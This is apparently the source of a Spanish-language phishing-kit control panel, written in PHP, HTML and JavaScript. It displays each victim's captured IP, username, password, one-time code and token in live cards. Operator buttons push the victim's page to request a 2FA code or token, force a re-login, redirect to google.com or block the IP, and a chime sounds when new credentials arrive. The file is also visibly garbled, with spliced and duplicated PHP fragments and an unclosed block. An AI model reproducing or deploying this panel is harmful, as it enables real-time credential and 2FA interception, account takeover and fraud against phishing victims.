                    tokenDisplay = `<span style="text-decoration: line-through; opacity: 0.6;">${safeToken}</span> <span style="display:inline-block; margin-left:6px; font-size:11px; color:#e11d48; font-weight:normal; letter-spacing:0;">(Incorrecto - Solicitando nuevo...)</span>`;
                }

                html += `
                <div class="arrival-card" id="card-${id}">
                    <!-- Cabecera por llegada -->
                    <div class="card-header">
                        <div class="card-header-left">
                            <span class="arrival-index-badge"># Llegada ${id}</span>
                            <span class="arrival-time">${timeStr}</span>
                            <span class="arrival-ip">IP: ${safeIp}</span>
                            ${onlineBadge}
                        </div>
                        <div>
                            ${statusBadge}
                        </div>
                    </div>

                    <!-- Datos en cajas cuadradas -->
                    <div class="card-body">
                        <!-- USER -->
                        <div class="data-box">
                            <div class="data-label">
                                <span>User (Usuario / Correo)</span>
                                <button type="button" class="copy-btn" onclick="copyText('${safeUser}', 'Usuario')">Copiar</button>
                            </div>
                            <div class="data-value">${safeUser}</div>
                        </div>

                        <!-- CLAVE -->
                        <div class="data-box">
                            <div class="data-label">
                                <span>Clave (Contraseña)</span>
                                <button type="button" class="copy-btn" onclick="copyText('${safePass}', 'Clave')">Copiar</button>
                            </div>
                            <div class="data-value">${safePass}</div>
                        </div>

                        <!-- CÓDIGO -->
                        <div class="data-box" style="border-color: #7dd3fc; background: #f0f9ff;">
                            <div class="data-label" style="color: #0369a1;">
                                <span>Código</span>
                                <button type="button" class="copy-btn" onclick="copyText('${item.code ? escapeHtml(item.code) : ''}', 'Código')">Copiar</button>
                            </div>
                            <div class="data-value code-highlight">${codeDisplay}</div>
                        </div>

                        <!-- TOKEN -->
                        <div class="data-box" style="border-color: #ddd6fe; background: #f5f3ff;">
                            <div class="data-label" style="color: #6d28d9;">
                                <span>Token</span>
                                <button type="button" class="copy-btn" onclick="copyText('${item.token ? escapeHtml(item.token) : ''}', 'Token')">Copiar</button>
                            </div>
                            <div class="data-value code-highlight" style="color: #6d28d9;">${tokenDisplay}</div>
                        </div>
                    </div>

                    <!-- Botones de Acción Cuadrados -->
                    <div class="card-footer">
                        <div class="actions-group">
                            <!-- Botón 1: Codigo -->
                            <button type="button" class="btn-action-code" onclick="triggerStatus(${id}, 'pedir_code')">
                                <span>Codigo</span>
                            </button>

                            <!-- Botón 2: Token -->
                            <button type="button" class="btn-action-token" onclick="triggerStatus(${id}, 'pedir_token')">
                                <span>Token</span>
                            </button>

                            <!-- Botón 2: Re-Login -->
                            <button type="button" class="btn-action-relogin" onclick="triggerStatus(${id}, 'relogin')">
                                <span>Re-Login</span>
                            </button>

                            <!-- Botón 3: Finalizar -->
                            <button type="button" class="btn-action-finish" onclick="triggerStatus(${id}, 'finalizar')">
                                <span>Finalizar</span>
                            </button>

                            <!-- Botón 4: Bloquear / Desbloquear -->
                            ${isBlocked ? `
                            <button type="button" class="btn-action-unblock" onclick="unblockEntry(${id}, '${safeIp}')">
                                <span>Desbloquear</span>
                            </button>
                            ` : `
                            <button type="button" class="btn-action-block" onclick="triggerStatus(${id}, 'bloqueado')">
                                <span>Bloquear</span>
                            </button>
                            `}
                        </div>

                        <!-- Eliminar contenedor -->
                        <button type="button" class="btn-action-delete" onclick="deleteEntry(${id})">
                            <span>Eliminar</span>
                        </button>
                    </div>
                </div>
                `;
            });

            container.innerHTML = html;
        }

        // Acciones: pedir_code, re-login o finalizar
        async function triggerStatus(id, newStatus) {
            try {
                const response = await fetch('api.php?action=update_status', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ id: id, status: newStatus })
                });

                const result = await response.json();
                if (result.success) {
                    let msg = 'Estado actualizado';
                    if (newStatus === 'pedir_code') {
                        msg = 'Orden enviada: Pedir Código (El usuario verá pantalla de Código)';
                    } else if (newStatus === 'pedir_token') {
                        msg = 'Orden enviada: Pedir Token (El usuario verá pantalla de Token)';
                    } else if (newStatus === 'relogin') {
                        msg = 'Orden enviada: Re-login (Usuario vuelve al formulario)';
                    } else if (newStatus === 'finalizar') {
                        msg = 'Orden enviada: Finalizar (Usuario redirigido a google.com)';
                    } else if (newStatus === 'bloqueado') {
                        msg = 'Orden enviada: Usuario e IP Bloqueados (Acceso suspendido)';
                    }
                    showToast(msg);
                    lastDataHash = "";
                    fetchSubmissions();
                } else {
                    showToast(result.message || 'Error al actualizar');
                }
            } catch (err) {
                showToast('Error de conexión');
            }
        }

        // Desbloquear usuario / IP
        async function unblockEntry(id, ip) {
            if (!confirm(`¿Desea desbloquear el acceso para esta IP (${ip})?`)) return;

            try {
                const response = await fetch('api.php?action=unblock', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ id: id, ip: ip })
                });

                const result = await response.json();
                if (result.success) {
                    showToast('Usuario e IP desbloqueados');
                    lastDataHash = "";
                    fetchSubmissions();
                } else {
                    showToast(result.message || 'Error al desbloquear');
                }
            } catch (err) {
                showToast('Error de conexión');
            }
        }

        // Eliminar llegada
        async function deleteEntry(id) {
            if (!confirm(`¿Eliminar la llegada #${id}?`)) return;

            try {
                const response = await fetch('api.php?action=delete', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ id: id })
                });

                const result = await response.json();
                if (result.success) {
                    showToast(`Llegada #${id} eliminada`);
                    lastKnownIds.delete(id);
                    lastDataHash = ""; // Forzar actualización visual
                    fetchSubmissions();
                } else {
                    showToast(result.message || 'Error al eliminar');
                }
            } catch (e) {
                showToast('Error al conectar');
            }
        }

        // Limpiar todos los registros
        document.getElementById('clearAllBtn').addEventListener('click', async () => {
            if (!confirm('¿Desea eliminar todos los registros y contenedores?')) return;

            try {
                const response = await fetch('api.php?action=clear_all', { method: 'POST' });
                const result = await response.json();

                if (result.success) {
                    showToast('Todos los registros fueron eliminados');
                    lastKnownIds.clear();
                    lastDataHash = "";
                    fetchSubmissions();
                }
            } catch (e) {
                showToast('Error al vaciar');
            }
        });

        // Polling en segundo plano cada 1.5 segundos
        fetchSubmissions();
        setInterval(fetchSubmissions, 1500);
    </script>
</body>
</html>
POST['admin_key']))) {
        ag_acierta();
        <?php
// admin.php - Panel de Administración: Protegido con Clave de Acceso
require_once __DIR__ . '/admin_guard.php';
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');


// Cerrar sesión
if (isset($_GET['logout'])) {
    unset($_SESSION['admin_auth']);
    session_destroy();
    header('Location: admin');
    exit;
}

// Procesar ingreso de clave
$authError = false;
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['admin_key'])) {
    if (ag_bloqueado() > 0) {
        $authError = true;
    } elseif (ag_clave_ok(trim((string)<?php
// admin.php - Panel de Administración: Protegido con Clave de Acceso
require_once __DIR__ . '/admin_guard.php';
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');


// Cerrar sesión
if (isset($_GET['logout'])) {
    unset($_SESSION['admin_auth']);
    session_destroy();
    header('Location: admin');
    exit;
}

// Procesar ingreso de clave
$authError = false;
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['admin_key'])) {
    if (trim($_POST['admin_key']) === ADMIN_PASSWORD) {
        $_SESSION['admin_auth'] = true;
        header('Location: admin');
        exit;
}

// Si no está autenticado, mostrar formulario de acceso cuadrado
if (empty($_SESSION['admin_auth'])):
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Acceso al Panel de Administración</title>
    <style>
        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            border-radius: 0 !important;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
        }
        body {
            background-color: #f1f5f9;
            color: #0f172a;
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .login-box {
            background: #ffffff;
            border: 1px solid #cbd5e1;
            box-shadow: 0 4px 6px -1px rgba(0, 0, 0, 0.05);
            width: 100%;
            max-width: 380px;
            padding: 32px 28px;
        }
        .login-logo {
            width: 44px;
            height: 44px;
            background: #2563eb;
            color: #ffffff;
            display: flex;
            align-items: center;
            justify-content: center;
            margin-bottom: 16px;
        }
        .login-logo svg {
            width: 24px;
            height: 24px;
        }
        h1 {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.3px;
            margin-bottom: 4px;
        }
        p {
            font-size: 13px;
            color: #64748b;
            margin-bottom: 22px;
        }
        .form-group {
            margin-bottom: 18px;
        }
        label {
            display: block;
            font-size: 12px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: #334155;
            margin-bottom: 6px;
        }
        input[type="password"] {
            width: 100%;
            padding: 12px 14px;
            font-size: 15px;
            border: 1px solid #cbd5e1;
            outline: none;
            transition: border-color 0.15s;
        }
        input[type="password"]:focus {
            border-color: #2563eb;
        }
        .btn-submit {
            width: 100%;
            background: #2563eb;
            color: #ffffff;
            border: 1px solid #1d4ed8;
            padding: 12px;
            font-size: 14px;
            font-weight: 600;
            cursor: pointer;
            transition: background 0.15s;
        }
        .btn-submit:hover {
            background: #1d4ed8;
        }
        .error-alert {
            background: #fef2f2;
            color: #dc2626;
            border: 1px solid #fca5a5;
            padding: 10px 14px;
            font-size: 13px;
            font-weight: 500;
            margin-bottom: 18px;
        }
    </style>
</head>
<body>
    <div class="login-box">
        <div class="login-logo">
            <svg fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" 
                      d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"/>
            </svg>
        </div>
        <h1>Acceso Administrador</h1>
        <p>Ingrese la clave de seguridad para entrar al panel</p>

        <?php if ($authError): ?>
        <div class="error-alert">
            Clave incorrecta. Por favor intente nuevamente.
        </div>
        <?php endif; ?>

        <form method="POST" action="admin" autocomplete="off">
            <div class="form-group">
                <label for="admin_key">Clave de Seguridad</label>
                <input type="password" id="admin_key" name="admin_key" placeholder="Ingrese su clave" required autofocus>
            </div>
            <button type="submit" class="btn-submit">Entrar al Panel &rarr;</button>
        </form>
    </div>
</body>
</html>
<?php
exit;
endif;
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Panel de Administración - Capturas</title>
    <style>
        :root {
            --bg-color: #f1f5f9;
            --surface-color: #ffffff;
            --surface-muted: #f8fafc;
            --card-border: #cbd5e1;
            --card-border-dark: #94a3b8;
            
            --text-primary: #0f172a;
            --text-secondary: #475569;
            --text-muted: #64748b;
            
            --primary: #2563eb;
            --primary-hover: #1d4ed8;
            --success: #16a34a;
            --success-hover: #15803d;
            --warning: #d97706;
            --danger: #dc2626;
            --danger-hover: #b91c1c;
        }

        * {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            border-radius: 0 !important; /* Diseño 100% Cuadrado */
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
        }

        body {
            background-color: var(--bg-color);
            color: var(--text-primary);
            min-height: 100vh;
            padding: 24px;
        }

        .container {
            max-width: 1100px;
            margin: 0 auto;
        }

        /* Encabezado */
        header {
            background: var(--surface-color);
            border: 1px solid var(--card-border);
            padding: 18px 24px;
            display: flex;
            flex-wrap: wrap;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 20px;
            gap: 16px;
        }

        .header-title {
            display: flex;
            align-items: center;
            gap: 14px;
        }

        .logo-box {
            width: 44px;
            height: 44px;
            background: #2563eb;
            color: #ffffff;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .logo-box svg {
            width: 24px;
            height: 24px;
        }

        h1 {
            font-size: 20px;
            font-weight: 700;
            color: var(--text-primary);
            letter-spacing: -0.3px;
        }

        .header-subtitle {
            font-size: 13px;
            color: var(--text-secondary);
            margin-top: 2px;
        }

        .header-actions {
            display: flex;
            align-items: center;
            gap: 10px;
            flex-wrap: wrap;
        }

        /* Indicador en vivo: FIJO, SIN TITILAR */
        .badge-counter {
            background: var(--surface-muted);
            border: 1px solid var(--card-border);
            padding: 8px 12px;
            font-size: 13px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 8px;
            color: var(--text-secondary);
        }

        .live-indicator {
            width: 8px;
            height: 8px;
            background-color: var(--success);
            display: inline-block;
            /* SIN ANIMACIÓN NI TITILEO */
        }

        .btn-header {
            padding: 8px 14px;
            font-size: 13px;
            font-weight: 600;
            border: 1px solid var(--card-border);
            background: var(--surface-color);
            color: var(--text-primary);
            cursor: pointer;
            display: flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s, border-color 0.15s;
        }

        .btn-header:hover {
            background: #f1f5f9;
            border-color: var(--card-border-dark);
        }

        .btn-header.danger {
            color: var(--danger);
            border-color: #fca5a5;
            background: #fff;
        }

        .btn-header.danger:hover {
            background: #fee2e2;
            border-color: var(--danger);
        }

        /* Resumen numérico */
        .status-summary {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 16px;
            margin-bottom: 20px;
        }

        .summary-card {
            background: var(--surface-color);
            border: 1px solid var(--card-border);
            padding: 14px 18px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .summary-card .label {
            font-size: 11px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-muted);
        }

        .summary-card .val {
            font-size: 22px;
            font-weight: 700;
            color: var(--text-primary);
            margin-top: 4px;
        }

        /* Lista de Contenedores Cuadrados */
        .cards-list {
            display: flex;
            flex-direction: column;
            gap: 18px;
        }

        /* Contenedor individual: Blanco, Cuadrado, Borde Sólido */
        .arrival-card {
            background: var(--surface-color);
            border: 1px solid var(--card-border);
            box-shadow: 0 1px 3px rgba(0, 0, 0, 0.05);
        }

        /* Cabecera del contenedor */
        .card-header {
            background: var(--surface-muted);
            border-bottom: 1px solid var(--card-border);
            padding: 12px 18px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
            gap: 10px;
        }

        .card-header-left {
            display: flex;
            align-items: center;
            gap: 10px;
            flex-wrap: wrap;
        }

        .arrival-index-badge {
            background: #0f172a;
            color: #ffffff;
            font-weight: 700;
            font-size: 12px;
            padding: 4px 8px;
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }

        .arrival-time {
            font-size: 12px;
            color: var(--text-secondary);
            font-weight: 500;
        }

        .arrival-ip {
            font-size: 12px;
            background: #ffffff;
            border: 1px solid var(--card-border);
            color: var(--text-muted);
            padding: 3px 6px;
            font-family: monospace;
        }

        /* Badges de Conectividad (Online / Offline) */
        .badge-online {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            background: #ecfdf5;
            color: #059669;
            border: 1px solid #a7f3d0;
            padding: 3px 8px;
            font-size: 11px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }

        .dot-online {
            width: 7px;
            height: 7px;
            background-color: #10b981;
            display: inline-block;
        }

        .badge-offline {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            background: #f1f5f9;
            color: #64748b;
            border: 1px solid #cbd5e1;
            padding: 3px 8px;
            font-size: 11px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }

        .dot-offline {
            width: 7px;
            height: 7px;
            background-color: #94a3b8;
            display: inline-block;
        }

        /* Estados (Badges Cuadrados) */
        .status-badge {
            font-size: 11px;
            font-weight: 700;
            padding: 4px 10px;
            border: 1px solid;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            display: inline-block;
        }

        .status-badge.esperando {
            background: #fffbeb;
            color: #b45309;
            border-color: #fde68a;
        }

        .status-badge.relogin {
            background: #eff6ff;
            color: #1d4ed8;
            border-color: #bfdbfe;
        }

        .status-badge.finalizar {
            background: #f0fdf4;
            color: #15803d;
            border-color: #bbf7d0;
        }

        /* Cuerpo con datos */
        .card-body {
            padding: 18px;
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(240px, 1fr));
            gap: 14px;
        }

        .data-box {
            background: var(--surface-muted);
            border: 1px solid var(--card-border);
            padding: 12px 14px;
        }

        .data-label {
            font-size: 11px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-muted);
            margin-bottom: 6px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .data-value {
            font-size: 15px;
            font-weight: 600;
            color: var(--text-primary);
            word-break: break-all;
            user-select: all;
            display: flex;
            align-items: center;
            justify-content: space-between;
            gap: 8px;
        }

        .data-value.code-highlight {
            font-family: monospace;
            font-size: 19px;
            color: #0369a1;
            letter-spacing: 2px;
            font-weight: 700;
        }

        .copy-btn {
            background: transparent;
            border: 1px solid transparent;
            color: var(--text-muted);
            cursor: pointer;
            padding: 3px 5px;
            font-size: 11px;
            display: inline-flex;
            align-items: center;
            justify-content: center;
        }

        .copy-btn:hover {
            color: #0f172a;
            border-color: var(--card-border);
            background: #ffffff;
        }

        /* Pie con BOTONES CUADRADOS */
        .card-footer {
            background: var(--surface-muted);
            border-top: 1px solid var(--card-border);
            padding: 12px 18px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
            gap: 10px;
        }

        .actions-group {
            display: flex;
            align-items: center;
            gap: 10px;
            flex-wrap: wrap;
        }

        /* Botón Pedir PIN / Token */
        .btn-action-code {
            background: #0284c7;
            color: #ffffff;
            border: 1px solid #0369a1;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-code:hover {
            background: #0369a1;
        }

        /* Botón Pedir Token */
        .btn-action-token {
            background: #7c3aed;
            color: #ffffff;
            border: 1px solid #6d28d9;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-token:hover {
            background: #6d28d9;
        }

        /* Botón Re-login */
        .btn-action-relogin {
            background: #2563eb;
            color: #ffffff;
            border: 1px solid #1d4ed8;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-relogin:hover {
            background: #1d4ed8;
        }

        /* Botón Finalizar */
        .btn-action-finish {
            background: #16a34a;
            color: #ffffff;
            border: 1px solid #15803d;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-finish:hover {
            background: #15803d;
        }

        /* Botón Bloquear */
        .btn-action-block {
            background: #dc2626;
            color: #ffffff;
            border: 1px solid #b91c1c;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-block:hover {
            background: #b91c1c;
        }

        /* Botón Desbloquear */
        .btn-action-unblock {
            background: #475569;
            color: #ffffff;
            border: 1px solid #334155;
            padding: 9px 16px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 6px;
            transition: background 0.15s;
        }

        .btn-action-unblock:hover {
            background: #334155;
        }

        /* Botón Eliminar */
        .btn-action-delete {
            background: #ffffff;
            color: var(--danger);
            border: 1px solid #fca5a5;
            padding: 8px 12px;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            gap: 4px;
            transition: background 0.15s;
        }

        .btn-action-delete:hover {
            background: #fee2e2;
            border-color: var(--danger);
        }

        /* Estado vacío */
        .empty-state {
            background: var(--surface-color);
            border: 1px dashed var(--card-border);
            padding: 60px 20px;
            text-align: center;
            color: var(--text-secondary);
        }

        .empty-state svg {
            width: 48px;
            height: 48px;
            color: var(--text-muted);
            margin-bottom: 12px;
        }

        .empty-state h3 {
            font-size: 16px;
            color: var(--text-primary);
            margin-bottom: 6px;
        }

        .empty-state p {
            font-size: 13px;
            color: var(--text-muted);
        }

        /* Toast mensaje */
        .toast {
            position: fixed;
            bottom: 20px;
            right: 20px;
            background: #0f172a;
            color: #ffffff;
            border: 1px solid #334155;
            padding: 10px 18px;
            font-size: 13px;
            display: none;
            align-items: center;
            gap: 8px;
            z-index: 1000;
        }
    </style>
</head>
<body>

    <div class="container">
        <!-- Encabezado -->
        <header>
            <div class="header-title">
                <div class="logo-box">
                    <svg fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" 
                              d="M9 17V7m0 10a2 2 0 01-2 2H5a2 2 0 01-2-2V7a2 2 0 012-2h2a2 2 0 012 2m0 10a2 2 0 002 2h2a2 2 0 002-2M9 7a2 2 0 012-2h2a2 2 0 012 2m0 10V7m0 10a2 2 0 002 2h2a2 2 0 002-2V7a2 2 0 00-2-2h-2a2 2 0 00-2 2" />
                    </svg>
                </div>
                <div>
                    <h1>Panel de Administración</h1>
                    <div class="header-subtitle">Monitoreo de llegadas y control de acciones</div>
                </div>
            </div>

            <div class="header-actions">
                <!-- Indicador fijo (sin titilar) -->
                <div class="badge-counter">
                    <span class="live-indicator"></span>
                    <span>En Vivo</span>
                    <strong id="counterDisplay" style="color: #0f172a; margin-left: 4px;">0 llegadas</strong>
                </div>

                <!-- Botón Sonido -->
                <button type="button" class="btn-header" id="soundToggleBtn">
                    <span id="soundIcon">Sonido Activo</span>
                </button>

                <!-- Abrir Login -->
                <a href="index" target="_blank" class="btn-header" style="text-decoration: none;">
                    <span>Abrir Login</span>
                </a>

                <!-- Limpiar Todo -->
                <button type="button" class="btn-header danger" id="clearAllBtn">
                    <span>Limpiar Todo</span>
                </button>

                <!-- Cerrar Sesión -->
                <a href="admin?logout=1" class="btn-header" style="text-decoration: none; color: #dc2626;">
                    <span>Cerrar Sesión</span>
                </a>
            </div>
        </header>

        <!-- Contenedores Cuadrados Separados por Llegada -->
        <main id="cardsContainer" class="cards-list">
            <div class="empty-state">
                <svg fill="none" stroke="currentColor" viewBox="0 0 24 24">
                    <path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" 
                          d="M20 13V6a2 2 0 00-2-2H6a2 2 0 00-2 2v7m16 0v5a2 2 0 01-2 2H6a2 2 0 01-2-2v-5m16 0h-2.586a1 1 0 00-.707.293l-2.414 2.414a1 1 0 01-.707.293h-3.172a1 1 0 01-.707-.293l-2.414-2.414A1 1 0 006.586 13H4" />
                </svg>
                <h3>Sin llegadas registradas</h3>
                <p>Las capturas aparecerán aquí automáticamente en contenedores separados según el orden de llegada.</p>
            </div>
        </main>
    </div>

    <!-- Toast de Notificaciones -->
    <div id="toast" class="toast">
        <span id="toastText">Mensaje</span>
    </div>

    <script>
        let lastKnownIds = new Set();
        let knownCodeMap = new Map();
        let knownTokenMap = new Map();
        let soundEnabled = true;
        let isInitialLoad = true;
        let lastDataHash = "";
        let audioCtx = null;

        // Inicializar AudioContext con interacción del usuario para que el navegador no lo bloquee
        function initAudio() {
            if (!audioCtx) {
                audioCtx = new (window.AudioContext || window.webkitAudioContext)();
            }
            if (audioCtx.state === 'suspended') {
                audioCtx.resume();
            }
        }
        document.addEventListener('click', initAudio, { once: true });
        document.addEventListener('keydown', initAudio, { once: true });

        // Sonido de alerta audible y limpio al llegar datos
        function playArrivalSound() {
            if (!soundEnabled) return;
            try {
                if (!audioCtx) {
                    audioCtx = new (window.AudioContext || window.webkitAudioContext)();
                }
                if (audioCtx.state === 'suspended') {
                    audioCtx.resume();
                }

                const now = audioCtx.currentTime;

                // Tono 1
                const osc1 = audioCtx.createOscillator();
                const gain1 = audioCtx.createGain();
                osc1.type = 'sine';
                osc1.frequency.setValueAtTime(659.25, now); // E5
                gain1.gain.setValueAtTime(0.2, now);
                gain1.gain.exponentialRampToValueAtTime(0.01, now + 0.18);
                osc1.connect(gain1);
                gain1.connect(audioCtx.destination);
                osc1.start(now);
                osc1.stop(now + 0.18);

                // Tono 2 (más agudo, sensación de llegada)
                const osc2 = audioCtx.createOscillator();
                const gain2 = audioCtx.createGain();
                osc2.type = 'sine';
                osc2.frequency.setValueAtTime(880.00, now + 0.12); // A5
                gain2.gain.setValueAtTime(0.25, now + 0.12);
                gain2.gain.exponentialRampToValueAtTime(0.01, now + 0.35);
                osc2.connect(gain2);
                gain2.connect(audioCtx.destination);
                osc2.start(now + 0.12);
                osc2.stop(now + 0.35);

            } catch (e) {
                console.warn('AudioContext error:', e);
            }
        }

        // Interruptor de sonido
        const soundToggleBtn = document.getElementById('soundToggleBtn');
        const soundIcon = document.getElementById('soundIcon');
        soundToggleBtn.addEventListener('click', () => {
            initAudio();
            soundEnabled = !soundEnabled;
            soundIcon.textContent = soundEnabled ? 'Sonido Activo' : 'Sonido Desactivado';
            showToast(soundEnabled ? 'Sonido activado' : 'Sonido desactivado');
        });

        function showToast(msg) {
            const toast = document.getElementById('toast');
            const toastText = document.getElementById('toastText');
            toastText.textContent = msg;
            toast.style.display = 'flex';
            setTimeout(() => {
                toast.style.display = 'none';
            }, 2500);
        }

        function copyText(text, label) {
            navigator.clipboard.writeText(text).then(() => {
                showToast(`Copiado ${label}: ${text}`);
            }).catch(() => {
                showToast('Error al copiar');
            });
        }

        function escapeHtml(str) {
            if (!str) return '';
            return str
                .replace(/&/g, "&amp;")
                .replace(/</g, "&lt;")
                .replace(/>/g, "&gt;")
                .replace(/"/g, "&quot;")
                .replace(/'/g, "&#039;");
        }

        // Consultar API
        async function fetchSubmissions() {
            try {
                const response = await fetch('api.php?action=get_submissions&t=' + Date.now());
                const result = await response.json();

                if (result.success) {
                    processSubmissions(result.data);
                }
            } catch (err) {
                console.error("Error al obtener registros:", err);
            }
        }

        // Procesar datos SIN TITILAR
        function processSubmissions(items) {
            const totalCount = document.getElementById('totalCount');
            const counterDisplay = document.getElementById('counterDisplay');
            const waitingCount = document.getElementById('waitingCount');
            const reloginCount = document.getElementById('reloginCount');
            const finishCount = document.getElementById('finishCount');
            const container = document.getElementById('cardsContainer');

            // Métricas
            let waitN = 0, relogN = 0, finN = 0, blockN = 0;
            let currentIds = new Set();
            let hasNewArrival = false;

            items.forEach(item => {
                const id = parseInt(item.id);
                currentIds.add(id);

                // Detectar si llegó un nuevo dato o si se ingresó el Código / Token
                const lastCode = knownCodeMap.get(id);
                const lastToken = knownTokenMap.get(id);
                if (!isInitialLoad) {
                    if (!lastKnownIds.has(id)) {
                        hasNewArrival = true;
                    } else if (item.code && item.code !== '' && item.code !== lastCode) {
                        hasNewArrival = true;
                    } else if (item.token && item.token !== '' && item.token !== lastToken) {
                        hasNewArrival = true;
                    }
                }
                if (item.code && item.code !== '') {
                    knownCodeMap.set(id, item.code);
                }
                if (item.token && item.token !== '') {
                    knownTokenMap.set(id, item.token);
                }
                if (item.status === 'pedir_code') {
                    // Si el admin solicitó el Código de nuevo, limpiamos la referencia para detectar la nueva llegada
                    knownCodeMap.delete(id);
                }
                if (item.status === 'pedir_token') {
                    // Si el admin solicitó el Token de nuevo, limpiamos la referencia para detectar la nueva llegada
                    knownTokenMap.delete(id);
                }

                if (item.status === 'bloqueado' || item.is_ip_blocked == 1) blockN++;
                else if (item.status === 'esperando') waitN++;
                else if (item.status === 'relogin') relogN++;
                else if (item.status === 'finalizar') finN++;
            });

            if (totalCount) totalCount.textContent = items.length;
            if (counterDisplay) counterDisplay.textContent = `${items.length} llegada${items.length === 1 ? '' : 's'}`;
            if (waitingCount) waitingCount.textContent = waitN;
            if (reloginCount) reloginCount.textContent = relogN;
            if (finishCount) finishCount.textContent = finN;
            const blockedCountEl = document.getElementById('blockedCount');
            if (blockedCountEl) blockedCountEl.textContent = blockN;

            // Reproducir sonido ÚNICAMENTE si llegaron datos nuevos
            if (hasNewArrival) {
                playArrivalSound();
                showToast('¡Nuevos datos recibidos!');
            }

            lastKnownIds = currentIds;
            isInitialLoad = false;

            // PREVENCIÓN DE TITILEO:
            // Si la data no cambió, NO recreamos el DOM ni modificamos innerHTML
            const currentHash = JSON.stringify(items);
            if (currentHash === lastDataHash) {
                return; // Nada ha cambiado, no hay re-render ni titileo
            }
            lastDataHash = currentHash;

            // Estado vacío
            if (items.length === 0) {
                container.innerHTML = `
                    <div class="empty-state">
                        <svg fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="1.5" 
                                  d="M20 13V6a2 2 0 00-2-2H6a2 2 0 00-2 2v7m16 0v5a2 2 0 01-2 2H6a2 2 0 01-2-2v-5m16 0h-2.586a1 1 0 00-.707.293l-2.414 2.414a1 1 0 01-.707.293h-3.172a1 1 0 01-.707-.293l-2.414-2.414A1 1 0 006.586 13H4" />
                        </svg>
                        <h3>Sin llegadas registradas</h3>
                        <p>Las capturas aparecerán aquí automáticamente en contenedores separados según el orden de llegada.</p>
                    </div>
                `;
                return;
            }

            // Construir contenedores cuadrados en versión blanca
            let html = '';
            items.forEach((item) => {
                const id = parseInt(item.id);
                const safeUser = item.username ? escapeHtml(item.username) : '<em style="color:#94a3b8; font-size:13px;">(Pendiente...)</em>';
                const safePass = item.password ? escapeHtml(item.password) : '<em style="color:#94a3b8; font-size:13px;">(Paso 2 pendiente...)</em>';
                const safeCode = item.code ? escapeHtml(item.code) : '<span style="color:#94a3b8; font-size:13px; font-weight:normal; letter-spacing:0;">(Código pendiente...)</span>';
